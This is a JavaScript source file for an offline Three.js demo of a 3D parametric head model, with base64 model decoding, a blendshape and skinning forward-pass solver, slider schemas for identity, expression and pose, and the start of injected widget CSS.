/**
 * Section 5: Real-Time Interactive 3D GNM Head Demo (WebGL / Three.js)
 *
 * Self-contained, offline-compatible (file://) modular widget exposing
 * `window.GNMSec5Demo`. Requires Three.js (r134 UMD), THREE.OrbitControls,
 * and `window.GNM_DATA` (from assets/model/gnm_data.js).
 */
(function (root) {
  'use strict';

  // ---------------------------------------------------------------------------
  // Base64 & Nested Array -> TypedArray decoding (browser & Node compatible)
  // ---------------------------------------------------------------------------
  function decodeBase64Bytes(b64) {
    if (typeof atob === 'function') {
      const bin = atob(b64);
      const len = bin.length;
      const bytes = new Uint8Array(len);
      for (let i = 0; i < len; i++) {
        bytes[i] = bin.charCodeAt(i);
      }
      return bytes;
    }
    if (typeof Buffer !== 'undefined') {
      const buf = Buffer.from(b64, 'base64');
      return new Uint8Array(buf.buffer, buf.byteOffset, buf.byteLength);
    }
    throw new Error('No base64 decoder available');
  }

  function flattenNumbers(arr, out) {
    for (let i = 0; i < arr.length; i++) {
      const el = arr[i];
      if (Array.isArray(el)) {
        flattenNumbers(el, out);
      } else {
        out.push(el);
      }
    }
    return out;
  }

  function decodeTypedArray(src, TypedCtor) {
    if (src == null) return null;
    if (src instanceof TypedCtor) return src;
    if (typeof src === 'string') {
      const bytes = decodeBase64Bytes(src);
      const aligned = new ArrayBuffer(bytes.byteLength);
      new Uint8Array(aligned).set(bytes);
      return new TypedCtor(aligned);
    }
    if (ArrayBuffer.isView(src)) {
      return new TypedCtor(src);
    }
    if (Array.isArray(src)) {
      if (src.length > 0 && Array.isArray(src[0])) {
        return new TypedCtor(flattenNumbers(src, []));
      }
      return new TypedCtor(src);
    }
    if (typeof src === 'object' && typeof src.data === 'string') {
      return decodeTypedArray(src.data, TypedCtor);
    }
    throw new Error('Unsupported typed array source');
  }

  // ---------------------------------------------------------------------------
  // Pure JS GNM Forward-Pass Solver (Zero per-frame allocations)
  // ---------------------------------------------------------------------------
  const DEG2RAD = Math.PI / 180.0;

  /**
   * Converts intrinsic YXZ Euler angles (yaw about +Y, pitch about +X, roll about +Z)
   * in radians to a GNM Rodrigues axis-angle vector written into out[offset..offset+2].
   * Matches gnm_common.rotation_matrix_to_axis_angles convention (angle in [0, pi]).
   */
  function eulerYXZToAxisAngle(pitch, yaw, roll, out, offset) {
    const nz = (pitch !== 0 ? 1 : 0) + (yaw !== 0 ? 1 : 0) + (roll !== 0 ? 1 : 0);
    if (nz === 0) {
      out[offset] = 0;
      out[offset + 1] = 0;
      out[offset + 2] = 0;
      return;
    }
    if (nz === 1) {
      out[offset] = pitch;
      out[offset + 1] = yaw;
      out[offset + 2] = roll;
      return;
    }

    // Quaternion composition q = q_y(yaw) * q_x(pitch) * q_z(roll)
    const hx = pitch * 0.5;
    const hy = yaw * 0.5;
    const hz = roll * 0.5;
    const cx = Math.cos(hx), sx = Math.sin(hx);
    const cy = Math.cos(hy), sy = Math.sin(hy);
    const cz = Math.cos(hz), sz = Math.sin(hz);

    let qw = cy * cx * cz + sy * sx * sz;
    let qx = cy * sx * cz + sy * cx * sz;
    let qy = sy * cx * cz - cy * sx * sz;
    let qz = cy * cx * sz - sy * sx * cz;

    if (qw < 0) {
      qw = -qw; qx = -qx; qy = -qy; qz = -qz;
    }
    const sinHalf = Math.sqrt(qx * qx + qy * qy + qz * qz);
    if (sinHalf < 1e-8) {
      out[offset] = 0;
      out[offset + 1] = 0;
      out[offset + 2] = 0;
      return;
    }
    const factor = (2.0 * Math.atan2(sinHalf, qw)) / sinHalf;
    out[offset] = qx * factor;
    out[offset + 1] = qy * factor;
    out[offset + 2] = qz * factor;
  }

  /**
   * Builds a sparse per-component representation (vertex indices + float32 xyz deltas)
   * from a quantized Int16Array (or dense Float32Array) basis of shape [K, V, 3].
   * Exact bit-identical match to dense evaluation while skipping zero displacements.
   */
  function buildSparseBasis(rawBasis, scales, numComponents, numVertices) {
    const isInt16 = rawBasis instanceof Int16Array;
    const components = new Array(numComponents);
    const stride = numVertices * 3;

    for (let k = 0; k < numComponents; k++) {
      const s = scales ? scales[k] : 1.0;
      const base = k * stride;
      let count = 0;
      if (isInt16) {
        for (let v = 0; v < numVertices; v++) {
          const i3 = base + v * 3;
          if (rawBasis[i3] !== 0 || rawBasis[i3 + 1] !== 0 || rawBasis[i3 + 2] !== 0) {
            count++;
          }
        }
      } else {
        for (let v = 0; v < numVertices; v++) {
          const i3 = base + v * 3;
          if (
            Math.abs(rawBasis[i3]) > 1e-9 ||
            Math.abs(rawBasis[i3 + 1]) > 1e-9 ||
            Math.abs(rawBasis[i3 + 2]) > 1e-9
          ) {
            count++;
          }
        }
      }

      const indices = new Uint16Array(count);
      const deltas = new Float32Array(count * 3);
      let dst = 0;
      if (isInt16) {
        for (let v = 0; v < numVertices; v++) {
          const i3 = base + v * 3;
          const x = rawBasis[i3];
          const y = rawBasis[i3 + 1];
          const z = rawBasis[i3 + 2];
          if (x !== 0 || y !== 0 || z !== 0) {
            indices[dst] = v;
            const d3 = dst * 3;
            deltas[d3] = x * s;
            deltas[d3 + 1] = y * s;
            deltas[d3 + 2] = z * s;
            dst++;
          }
        }
      } else {
        for (let v = 0; v < numVertices; v++) {
          const i3 = base + v * 3;
          const x = rawBasis[i3];
          const y = rawBasis[i3 + 1];
          const z = rawBasis[i3 + 2];
          if (Math.abs(x) > 1e-9 || Math.abs(y) > 1e-9 || Math.abs(z) > 1e-9) {
            indices[dst] = v;
            const d3 = dst * 3;
            deltas[d3] = x * s;
            deltas[d3 + 1] = y * s;
            deltas[d3 + 2] = z * s;
            dst++;
          }
        }
      }
      components[k] = { count: count, indices: indices, deltas: deltas };
    }
    return components;
  }

  /**
   * Unpacks `window.GNM_DATA` into normalized typed arrays.
   */
  function unpackModelData(raw) {
    if (!raw) throw new Error('GNM_DATA is not loaded');

    const templateVertices = decodeTypedArray(raw.templateVertices, Float32Array);
    const numVertices = raw.numVertices || (templateVertices.length / 3);
    const numUvVertices = raw.numUvVertices || numVertices;

    const triangles = decodeTypedArray(raw.triangles, Uint16Array);
    const uvTriangles = raw.uvTriangles ? decodeTypedArray(raw.uvTriangles, Uint16Array) : triangles;
    const uvVertexRemap = raw.uvVertexRemap ? decodeTypedArray(raw.uvVertexRemap, Uint16Array) : null;
    const uvCoords = raw.uvCoords ? decodeTypedArray(raw.uvCoords, Float32Array) : null;
    const vertexColorsU8 = raw.vertexColors ? decodeTypedArray(raw.vertexColors, Uint8Array) : null;

    const templateJointPositions = decodeTypedArray(raw.templateJointPositions, Float32Array);
    const numJoints = raw.numJoints || (templateJointPositions.length / 3);
    const jointParentIndices = Int32Array.from(raw.jointParentIndices || [-1, 0, 1, 1]);
    const jointNames = raw.jointNames || ['neck', 'head', 'left_eye', 'right_eye'];

    const skinningWeights = decodeTypedArray(raw.skinningWeights, Float32Array);

    const idObj = raw.identityBasis;
    const idIsF32 = idObj && idObj.dtype === 'float32';
    const identityBasisRaw = decodeTypedArray(idObj.data || idObj, idIsF32 ? Float32Array : Int16Array);
    const identityScales = idObj.scales ? Float32Array.from(idObj.scales) : null;
    const numIdentity = raw.numIdentity || (identityScales ? identityScales.length : 10);

    const jointIdentityBasis = decodeTypedArray(raw.jointIdentityBasis, Float32Array);

    const exObj = raw.expressionBasis;
    const exIsF32 = exObj && exObj.dtype === 'float32';
    const expressionBasisRaw = decodeTypedArray(exObj.data || exObj, exIsF32 ? Float32Array : Int16Array);
    const expressionScales = exObj.scales ? Float32Array.from(exObj.scales) : null;
    const numExpression = raw.numExpression || (expressionScales ? expressionScales.length : 21);

    const partTriangles = {};
    if (raw.partTriangles) {
      Object.keys(raw.partTriangles).forEach((k) => {
        partTriangles[k] = decodeTypedArray(raw.partTriangles[k], Uint16Array);
      });
    }

    return {
      raw: raw,
      numVertices: numVertices,
      numUvVertices: numUvVertices,
      numJoints: numJoints,
      numIdentity: numIdentity,
      numExpression: numExpression,
      templateVertices: templateVertices,
      triangles: triangles,
      uvTriangles: uvTriangles,
      uvVertexRemap: uvVertexRemap,
      uvCoords: uvCoords,
      vertexColorsU8: vertexColorsU8,
      templateJointPositions: templateJointPositions,
      jointParentIndices: jointParentIndices,
      jointNames: jointNames,
      skinningWeights: skinningWeights,
      identityBasisRaw: identityBasisRaw,
      identityScales: identityScales,
      jointIdentityBasis: jointIdentityBasis,
      expressionBasisRaw: expressionBasisRaw,
      expressionScales: expressionScales,
      partTriangles: partTriangles,
    };
  }

  class GNMSolver {
    constructor(modelData) {
      const data = modelData.templateVertices instanceof Float32Array
        ? modelData
        : unpackModelData(modelData);

      this.numVertices = data.numVertices;
      this.numJoints = data.numJoints;
      this.numIdentity = data.numIdentity;
      this.numExpression = data.numExpression;

      this.templateVertices = data.templateVertices;
      this.templateJointPositions = data.templateJointPositions;
      this.jointParentIndices = data.jointParentIndices;
      this.jointIdentityBasis = data.jointIdentityBasis;
      this.triangles = data.triangles;

      // Build visible triangle index flat array for fast normal computation
      if (data.partTriangles && data.partTriangles.visible && data.triangles) {
        const visIds = data.partTriangles.visible;
        const visTris = new Uint16Array(visIds.length * 3);
        const allTris = data.triangles;
        for (let i = 0; i < visIds.length; i++) {
          const t3 = visIds[i] * 3;
          const d3 = i * 3;
          visTris[d3] = allTris[t3];
          visTris[d3 + 1] = allTris[t3 + 1];
          visTris[d3 + 2] = allTris[t3 + 2];
        }
        this.normalTriangles = visTris;
      } else {
        this.normalTriangles = data.triangles;
      }

      // Sparse basis for high-FPS blendshape evaluation (exact bit match)
      this.identitySparse = buildSparseBasis(
        data.identityBasisRaw,
        data.identityScales,
        this.numIdentity,
        this.numVertices
      );
      this.expressionSparse = buildSparseBasis(
        data.expressionBasisRaw,
        data.expressionScales,
        this.numExpression,
        this.numVertices
      );

      // Interleave skinning weights (J, V) -> (V, J) for cache-friendly LBS
      const V = this.numVertices;
      const J = this.numJoints;
      const sw = data.skinningWeights;
      this.skinningWeightsInterleaved = new Float32Array(V * J);
      for (let v = 0; v < V; v++) {
        const base = v * J;
        for (let j = 0; j < J; j++) {
          this.skinningWeightsInterleaved[base + j] = sw[j * V + v];
        }
      }

      // Pre-allocated scratch buffers (zero allocations per frame)
      this.bindVerts = new Float32Array(V * 3);
      this.posedVerts = new Float32Array(V * 3);
      this.vertexNormals = new Float32Array(V * 3);
      this.bindJoints = new Float32Array(J * 3);
      this.localR = new Float32Array(J * 9);
      this.worldR = new Float32Array(J * 9);
      this.worldT = new Float32Array(J * 3);
      this.skinT = new Float32Array(J * 3);
    }

    /**
     * Exact GNM forward pass:
     *   V_B = T + sum(beta_i * I_i) + sum(phi_j * E_j)
     *   J_B = J + sum(beta_i * Q_i)
     *   X_k = FK(J_B, Rodrigues(rotations), translation)
     *   V_W = LBS(V_B, J_B, X_k, skinning_weights)
     */
    evaluate(identity, expression, rotations, translation) {
      const V = this.numVertices;
      const J = this.numJoints;
      const bindVerts = this.bindVerts;
      const posedVerts = this.posedVerts;
      const bindJoints = this.bindJoints;

      // 1. V_B = T + sum(beta_i * I_i) + sum(phi_j * E_j)
      bindVerts.set(this.templateVertices);

      if (identity) {
        const idLen = Math.min(identity.length, this.numIdentity);
        for (let k = 0; k < idLen; k++) {
          const w = identity[k];
          if (w === 0) continue;
          const comp = this.identitySparse[k];
          const idx = comp.indices;
          const del = comp.deltas;
          const cnt = comp.count;
          for (let i = 0; i < cnt; i++) {
            const vIdx3 = idx[i] * 3;
            const d3 = i * 3;
            bindVerts[vIdx3] += w * del[d3];
            bindVerts[vIdx3 + 1] += w * del[d3 + 1];
            bindVerts[vIdx3 + 2] += w * del[d3 + 2];
          }
        }
      }

      if (expression) {
        const exLen = Math.min(expression.length, this.numExpression);
        for (let k = 0; k < exLen; k++) {
          const w = expression[k];
          if (w === 0) continue;
          const comp = this.expressionSparse[k];
          const idx = comp.indices;
          const del = comp.deltas;
          const cnt = comp.count;
          for (let i = 0; i < cnt; i++) {
            const vIdx3 = idx[i] * 3;
            const d3 = i * 3;
            bindVerts[vIdx3] += w * del[d3];
            bindVerts[vIdx3 + 1] += w * del[d3 + 1];
            bindVerts[vIdx3 + 2] += w * del[d3 + 2];
          }
        }
      }

      // 2. J_B = J + sum(beta_i * Q_i)
      bindJoints.set(this.templateJointPositions);
      if (identity && this.jointIdentityBasis) {
        const idLen = Math.min(identity.length, this.numIdentity);
        const qBasis = this.jointIdentityBasis;
        const jStride = J * 3;
        for (let k = 0; k < idLen; k++) {
          const w = identity[k];
          if (w === 0) continue;
          const base = k * jStride;
          for (let m = 0; m < jStride; m++) {
            bindJoints[m] += w * qBasis[base + m];
          }
        }
      }

      // Fast path when pose is strictly identity
      let hasPose = false;
      if (rotations) {
        for (let i = 0; i < J * 3; i++) {
          if (rotations[i] !== 0) { hasPose = true; break; }
        }
      }
      const tx = translation ? translation[0] : 0;
      const ty = translation ? translation[1] : 0;
      const tz = translation ? translation[2] : 0;
      if (!hasPose && tx === 0 && ty === 0 && tz === 0) {
        posedVerts.set(bindVerts);
        return posedVerts;
      }

      // 3. Rodrigues axis-angle -> 3x3 local rotation matrices
      const localR = this.localR;
      for (let j = 0; j < J; j++) {
        const rOff = j * 9;
        const ax = rotations ? rotations[j * 3] : 0;
        const ay = rotations ? rotations[j * 3 + 1] : 0;
        const az = rotations ? rotations[j * 3 + 2] : 0;
        const normSq = ax * ax + ay * ay + az * az;
        if (normSq < 1e-12) {
          localR[rOff] = 1; localR[rOff + 1] = 0; localR[rOff + 2] = 0;
          localR[rOff + 3] = 0; localR[rOff + 4] = 1; localR[rOff + 5] = 0;
          localR[rOff + 6] = 0; localR[rOff + 7] = 0; localR[rOff + 8] = 1;
        } else {
          const angle = Math.sqrt(normSq);
          const invA = 1.0 / angle;
          const ux = ax * invA;
          const uy = ay * invA;
          const uz = az * invA;
          const s = Math.sin(angle);
          const c = Math.cos(angle);
          const omc = 1.0 - c;

          localR[rOff] = c + ux * ux * omc;
          localR[rOff + 1] = ux * uy * omc - uz * s;
          localR[rOff + 2] = ux * uz * omc + uy * s;
          localR[rOff + 3] = uy * ux * omc + uz * s;
          localR[rOff + 4] = c + uy * uy * omc;
          localR[rOff + 5] = uy * uz * omc - ux * s;
          localR[rOff + 6] = uz * ux * omc - uy * s;
          localR[rOff + 7] = uz * uy * omc + ux * s;
          localR[rOff + 8] = c + uz * uz * omc;
        }
      }

      // 4. Forward kinematics along parent chain [-1, 0, 1, 1]
      const worldR = this.worldR;
      const worldT = this.worldT;
      const skinT = this.skinT;
      const parents = this.jointParentIndices;

      for (let m = 0; m < 9; m++) worldR[m] = localR[m];
      worldT[0] = bindJoints[0] + tx;
      worldT[1] = bindJoints[1] + ty;
      worldT[2] = bindJoints[2] + tz;

      for (let j = 1; j < J; j++) {
        const p = parents[j];
        const pR = p * 9;
        const jR = j * 9;
        const pT = p * 3;
        const jT = j * 3;

        const a00 = worldR[pR], a01 = worldR[pR + 1], a02 = worldR[pR + 2];
        const a10 = worldR[pR + 3], a11 = worldR[pR + 4], a12 = worldR[pR + 5];
        const a20 = worldR[pR + 6], a21 = worldR[pR + 7], a22 = worldR[pR + 8];

        const b00 = localR[jR], b01 = localR[jR + 1], b02 = localR[jR + 2];
        const b10 = localR[jR + 3], b11 = localR[jR + 4], b12 = localR[jR + 5];
        const b20 = localR[jR + 6], b21 = localR[jR + 7], b22 = localR[jR + 8];

        worldR[jR] = a00 * b00 + a01 * b10 + a02 * b20;
        worldR[jR + 1] = a00 * b01 + a01 * b11 + a02 * b21;
        worldR[jR + 2] = a00 * b02 + a01 * b12 + a02 * b22;
        worldR[jR + 3] = a10 * b00 + a11 * b10 + a12 * b20;
        worldR[jR + 4] = a10 * b01 + a11 * b11 + a12 * b21;
        worldR[jR + 5] = a10 * b02 + a11 * b12 + a12 * b22;
        worldR[jR + 6] = a20 * b00 + a21 * b10 + a22 * b20;
        worldR[jR + 7] = a20 * b01 + a21 * b11 + a22 * b21;
        worldR[jR + 8] = a20 * b02 + a21 * b12 + a22 * b22;

        const dx = bindJoints[jT] - bindJoints[pT];
        const dy = bindJoints[jT + 1] - bindJoints[pT + 1];
        const dz = bindJoints[jT + 2] - bindJoints[pT + 2];

        worldT[jT] = worldT[pT] + a00 * dx + a01 * dy + a02 * dz;
        worldT[jT + 1] = worldT[pT + 1] + a10 * dx + a11 * dy + a12 * dz;
        worldT[jT + 2] = worldT[pT + 2] + a20 * dx + a21 * dy + a22 * dz;
      }

      // Bind-to-world translation: skinT[j] = worldT[j] - worldR[j] * J_B[j]
      for (let j = 0; j < J; j++) {
        const r = j * 9;
        const t = j * 3;
        const jx = bindJoints[t], jy = bindJoints[t + 1], jz = bindJoints[t + 2];
        skinT[t] = worldT[t] - (worldR[r] * jx + worldR[r + 1] * jy + worldR[r + 2] * jz);
        skinT[t + 1] = worldT[t + 1] - (worldR[r + 3] * jx + worldR[r + 4] * jy + worldR[r + 5] * jz);
        skinT[t + 2] = worldT[t + 2] - (worldR[r + 6] * jx + worldR[r + 7] * jy + worldR[r + 8] * jz);
      }

      // 5. Linear Blend Skinning (fast unrolled loop for J === 4)
      const weights = this.skinningWeightsInterleaved;
      if (J === 4) {
        const r0_00 = worldR[0], r0_01 = worldR[1], r0_02 = worldR[2],
          r0_10 = worldR[3], r0_11 = worldR[4], r0_12 = worldR[5],
          r0_20 = worldR[6], r0_21 = worldR[7], r0_22 = worldR[8],
          t0_0 = skinT[0], t0_1 = skinT[1], t0_2 = skinT[2];
        const r1_00 = worldR[9], r1_01 = worldR[10], r1_02 = worldR[11],
          r1_10 = worldR[12], r1_11 = worldR[13], r1_12 = worldR[14],
          r1_20 = worldR[15], r1_21 = worldR[16], r1_22 = worldR[17],
          t1_0 = skinT[3], t1_1 = skinT[4], t1_2 = skinT[5];
        const r2_00 = worldR[18], r2_01 = worldR[19], r2_02 = worldR[20],
          r2_10 = worldR[21], r2_11 = worldR[22], r2_12 = worldR[23],
          r2_20 = worldR[24], r2_21 = worldR[25], r2_22 = worldR[26],
          t2_0 = skinT[6], t2_1 = skinT[7], t2_2 = skinT[8];
        const r3_00 = worldR[27], r3_01 = worldR[28], r3_02 = worldR[29],
          r3_10 = worldR[30], r3_11 = worldR[31], r3_12 = worldR[32],
          r3_20 = worldR[33], r3_21 = worldR[34], r3_22 = worldR[35],
          t3_0 = skinT[9], t3_1 = skinT[10], t3_2 = skinT[11];

        for (let v = 0, vIdx3 = 0, v4 = 0; v < V; v++, vIdx3 += 3, v4 += 4) {
          const vx = bindVerts[vIdx3];
          const vy = bindVerts[vIdx3 + 1];
          const vz = bindVerts[vIdx3 + 2];

          const w0 = weights[v4];
          const w1 = weights[v4 + 1];
          const w2 = weights[v4 + 2];
          const w3 = weights[v4 + 3];

          let ox = 0, oy = 0, oz = 0;
          if (w0 !== 0) {
            ox += w0 * (r0_00 * vx + r0_01 * vy + r0_02 * vz + t0_0);
            oy += w0 * (r0_10 * vx + r0_11 * vy + r0_12 * vz + t0_1);
            oz += w0 * (r0_20 * vx + r0_21 * vy + r0_22 * vz + t0_2);
          }
          if (w1 !== 0) {
            ox += w1 * (r1_00 * vx + r1_01 * vy + r1_02 * vz + t1_0);
            oy += w1 * (r1_10 * vx + r1_11 * vy + r1_12 * vz + t1_1);
            oz += w1 * (r1_20 * vx + r1_21 * vy + r1_22 * vz + t1_2);
          }
          if (w2 !== 0) {
            ox += w2 * (r2_00 * vx + r2_01 * vy + r2_02 * vz + t2_0);
            oy += w2 * (r2_10 * vx + r2_11 * vy + r2_12 * vz + t2_1);
            oz += w2 * (r2_20 * vx + r2_21 * vy + r2_22 * vz + t2_2);
          }
          if (w3 !== 0) {
            ox += w3 * (r3_00 * vx + r3_01 * vy + r3_02 * vz + t3_0);
            oy += w3 * (r3_10 * vx + r3_11 * vy + r3_12 * vz + t3_1);
            oz += w3 * (r3_20 * vx + r3_21 * vy + r3_22 * vz + t3_2);
          }

          posedVerts[vIdx3] = ox;
          posedVerts[vIdx3 + 1] = oy;
          posedVerts[vIdx3 + 2] = oz;
        }
      } else {
        for (let v = 0; v < V; v++) {
          const vIdx3 = v * 3;
          const vJ = v * J;
          const vx = bindVerts[vIdx3], vy = bindVerts[vIdx3 + 1], vz = bindVerts[vIdx3 + 2];
          let ox = 0, oy = 0, oz = 0;
          for (let j = 0; j < J; j++) {
            const w = weights[vJ + j];
            if (w === 0) continue;
            const r = j * 9;
            const t = j * 3;
            ox += w * (worldR[r] * vx + worldR[r + 1] * vy + worldR[r + 2] * vz + skinT[t]);
            oy += w * (worldR[r + 3] * vx + worldR[r + 4] * vy + worldR[r + 5] * vz + skinT[t + 1]);
            oz += w * (worldR[r + 6] * vx + worldR[r + 7] * vy + worldR[r + 8] * vz + skinT[t + 2]);
          }
          posedVerts[vIdx3] = ox;
          posedVerts[vIdx3 + 1] = oy;
          posedVerts[vIdx3 + 2] = oz;
        }
      }

      return posedVerts;
    }

    /**
     * Zero-allocation area-weighted smooth vertex normals on the welded
     * 17,821-vertex topology (area-weighted smooth vertex normals).
     */
    computeVertexNormals(trianglesOverride) {
      const tris = trianglesOverride || this.normalTriangles;
      const verts = this.posedVerts;
      const norms = this.vertexNormals;
      norms.fill(0);

      const nIdx = tris.length;
      for (let i = 0; i < nIdx; i += 3) {
        const i0 = tris[i] * 3;
        const i1 = tris[i + 1] * 3;
        const i2 = tris[i + 2] * 3;

        const v0x = verts[i0], v0y = verts[i0 + 1], v0z = verts[i0 + 2];
        const e1x = verts[i1] - v0x, e1y = verts[i1 + 1] - v0y, e1z = verts[i1 + 2] - v0z;
        const e2x = verts[i2] - v0x, e2y = verts[i2 + 1] - v0y, e2z = verts[i2 + 2] - v0z;

        const nx = e1y * e2z - e1z * e2y;
        const ny = e1z * e2x - e1x * e2z;
        const nz = e1x * e2y - e1y * e2x;

        norms[i0] += nx; norms[i0 + 1] += ny; norms[i0 + 2] += nz;
        norms[i1] += nx; norms[i1 + 1] += ny; norms[i1 + 2] += nz;
        norms[i2] += nx; norms[i2 + 1] += ny; norms[i2 + 2] += nz;
      }

      const numCoords = this.numVertices * 3;
      for (let i = 0; i < numCoords; i += 3) {
        const nx = norms[i], ny = norms[i + 1], nz = norms[i + 2];
        const len = Math.sqrt(nx * nx + ny * ny + nz * nz);
        if (len > 1e-8) {
          const inv = 1.0 / len;
          norms[i] = nx * inv;
          norms[i + 1] = ny * inv;
          norms[i + 2] = nz * inv;
        }
      }
      return norms;
    }
  }

  // ---------------------------------------------------------------------------
  // Parameter Schema & Presets
  // ---------------------------------------------------------------------------
  const IDENTITY_GROUPS = [
    {
      id: 'id-head',
      title: 'Skin / Head',
      badge: '5 PCs',
      items: [
        { index: 0, key: 'head_000', label: 'Head PC 1', min: -3, max: 3, step: 0.05, def: 0 },
        { index: 1, key: 'head_001', label: 'Head PC 2', min: -3, max: 3, step: 0.05, def: 0 },
        { index: 2, key: 'head_002', label: 'Head PC 3', min: -3, max: 3, step: 0.05, def: 0 },
        { index: 3, key: 'head_003', label: 'Head PC 4', min: -3, max: 3, step: 0.05, def: 0 },
        { index: 4, key: 'head_004', label: 'Head PC 5', min: -3, max: 3, step: 0.05, def: 0 },
      ],
    },
    {
      id: 'id-teeth',
      title: 'Teeth',
      badge: '3 PCs',
      items: [
        { index: 5, key: 'teeth_000', label: 'Teeth PC 1', min: -3, max: 3, step: 0.05, def: 0 },
        { index: 6, key: 'teeth_001', label: 'Teeth PC 2', min: -3, max: 3, step: 0.05, def: 0 },
        { index: 7, key: 'teeth_002', label: 'Teeth PC 3', min: -3, max: 3, step: 0.05, def: 0 },
      ],
    },
    {
      id: 'id-eyes',
      title: 'Eyeballs',
      badge: '2 PCs',
      items: [
        { index: 8, key: 'eyes_000', label: 'Eyeball PC 1', min: -3, max: 3, step: 0.05, def: 0 },
        { index: 9, key: 'eyes_001', label: 'Eyeball PC 2', min: -3, max: 3, step: 0.05, def: 0 },
      ],
    },
  ];

  const EXPRESSION_GROUPS = [
    {
      id: 'ex-left-eye',
      title: 'Left Eye Region',
      badge: '5 PCs',
      hasMirrorToggle: true,
      items: [
        { index: 0, key: 'left_eye_region_000', label: 'Left Eye PC 1', min: -3, max: 3, step: 0.05, def: 0, mirrorPartner: 5 },
        { index: 1, key: 'left_eye_region_001', label: 'Left Eye PC 2', min: -3, max: 3, step: 0.05, def: 0, mirrorPartner: 6 },
        { index: 2, key: 'left_eye_region_002', label: 'Left Eye PC 3', min: -3, max: 3, step: 0.05, def: 0, mirrorPartner: 7 },
        { index: 3, key: 'left_eye_region_003', label: 'Left Eye PC 4', min: -3, max: 3, step: 0.05, def: 0, mirrorPartner: 8 },
        { index: 4, key: 'left_eye_region_004', label: 'Left Eye PC 5', min: -3, max: 3, step: 0.05, def: 0, mirrorPartner: 9 },
      ],
    },
    {
      id: 'ex-right-eye',
      title: 'Right Eye Region',
      badge: '5 PCs',
      items: [
        { index: 5, key: 'right_eye_region_000', label: 'Right Eye PC 1', min: -3, max: 3, step: 0.05, def: 0, mirrorPartner: 0 },
        { index: 6, key: 'right_eye_region_001', label: 'Right Eye PC 2', min: -3, max: 3, step: 0.05, def: 0, mirrorPartner: 1 },
        { index: 7, key: 'right_eye_region_002', label: 'Right Eye PC 3', min: -3, max: 3, step: 0.05, def: 0, mirrorPartner: 2 },
        { index: 8, key: 'right_eye_region_003', label: 'Right Eye PC 4', min: -3, max: 3, step: 0.05, def: 0, mirrorPartner: 3 },
        { index: 9, key: 'right_eye_region_004', label: 'Right Eye PC 5', min: -3, max: 3, step: 0.05, def: 0, mirrorPartner: 4 },
      ],
    },
    {
      id: 'ex-lower-face',
      title: 'Lower Face Region',
      badge: '5 PCs',
      items: [
        { index: 10, key: 'lower_face_region_000', label: 'Lower Face PC 1', min: -3, max: 3, step: 0.05, def: 0 },
        { index: 11, key: 'lower_face_region_001', label: 'Lower Face PC 2', min: -3, max: 3, step: 0.05, def: 0 },
        { index: 12, key: 'lower_face_region_002', label: 'Lower Face PC 3', min: -3, max: 3, step: 0.05, def: 0 },
        { index: 13, key: 'lower_face_region_003', label: 'Lower Face PC 4', min: -3, max: 3, step: 0.05, def: 0 },
        { index: 14, key: 'lower_face_region_004', label: 'Lower Face PC 5', min: -3, max: 3, step: 0.05, def: 0 },
      ],
    },
    {
      id: 'ex-tongue',
      title: 'Tongue',
      badge: 'Mean + 4 PCs',
      items: [
        { index: 15, key: 'tongue_mean', label: 'Tongue Mean (Comp. 0)', min: -0.5, max: 1.5, step: 0.05, def: 0 },
        { index: 16, key: 'tongue_000', label: 'Tongue PC 1 (Protrude)', min: -3, max: 3, step: 0.05, def: 0 },
        { index: 17, key: 'tongue_001', label: 'Tongue PC 2', min: -3, max: 3, step: 0.05, def: 0 },
        { index: 18, key: 'tongue_002', label: 'Tongue PC 3', min: -3, max: 3, step: 0.05, def: 0 },
        { index: 19, key: 'tongue_003', label: 'Tongue PC 4', min: -3, max: 3, step: 0.05, def: 0 },
      ],
    },
    {
      id: 'ex-pupil',
      title: 'Eyeball (Pupil Dilation)',
      badge: '1 PC',
      items: [
        { index: 20, key: 'pupils_000', label: 'Pupil Dilation', min: -3, max: 3, step: 0.05, def: 0 },
      ],
    },
  ];

  // Pose sliders stored as degrees in state.poseDeg:
  // [neckP, neckY, neckR, headP, headY, headR, lEyeP, lEyeY, rEyeP, rEyeY]
  const POSE_GROUPS = [
    {
      id: 'pose-neck',
      title: 'Neck Joint',
      badge: '3 DoF',
      items: [
        { index: 0, key: 'neck_pitch', label: 'Pitch', min: -25, max: 25, step: 0.5, def: 0, unit: '°' },
        { index: 1, key: 'neck_yaw', label: 'Yaw', min: -35, max: 35, step: 0.5, def: 0, unit: '°' },
        { index: 2, key: 'neck_roll', label: 'Roll', min: -20, max: 20, step: 0.5, def: 0, unit: '°' },
      ],
    },
    {
      id: 'pose-head',
      title: 'Head Joint',
      badge: '3 DoF',
      items: [
        { index: 3, key: 'head_pitch', label: 'Pitch', min: -30, max: 30, step: 0.5, def: 0, unit: '°' },
        { index: 4, key: 'head_yaw', label: 'Yaw', min: -45, max: 45, step: 0.5, def: 0, unit: '°' },
        { index: 5, key: 'head_roll', label: 'Roll', min: -25, max: 25, step: 0.5, def: 0, unit: '°' },
      ],
    },
    {
      id: 'pose-eyes',
      title: 'Eye Gaze',
      badge: '2 × 2 DoF',
      hasCoupleToggle: true,
      items: [
        { index: 6, key: 'left_eye_pitch', label: 'Left Eye Pitch', min: -25, max: 25, step: 0.5, def: 0, unit: '°', couplePartner: 8 },
        { index: 7, key: 'left_eye_yaw', label: 'Left Eye Yaw', min: -35, max: 35, step: 0.5, def: 0, unit: '°', couplePartner: 9 },
        { index: 8, key: 'right_eye_pitch', label: 'Right Eye Pitch', min: -25, max: 25, step: 0.5, def: 0, unit: '°', couplePartner: 6 },
        { index: 9, key: 'right_eye_yaw', label: 'Right Eye Yaw', min: -35, max: 35, step: 0.5, def: 0, unit: '°', couplePartner: 7 },
      ],
    },
  ];

  // Lighting & wireframe palette (Academic Light)
  const SCENE_CFG = {
    hemiSky: 0xf8fbff,
    hemiGround: 0xcbd5e1,
    hemiIntensity: 0.72,
    keyIntensity: 1.05,
    fillIntensity: 0.48,
    rimIntensity: 0.52,
    wireColor: 0x0b2540,
    wireOpacity: 0.28,
  };

  // ---------------------------------------------------------------------------
  // Scoped CSS injection
  // ---------------------------------------------------------------------------
  const STYLE_ID = 'gnm-sec5-widget-styles';

  function injectStyles() {
    if (typeof document === 'undefined' || document.getElementById(STYLE_ID)) return;
    const style = document.createElement('style');
    style.id = STYLE_ID;
    style.textContent = `
.gnm-s5-root {
  --s5-bg: var(--bg-surface, #ffffff);
  --s5-bg-muted: var(--bg-subtle, #f4f6fa);
  --s5-bg-elev: var(--bg-elevated, #ffffff);
  --s5-border: var(--border-color, #dde3ec);
  --s5-border-strong: var(--border-strong, #c5d0df);
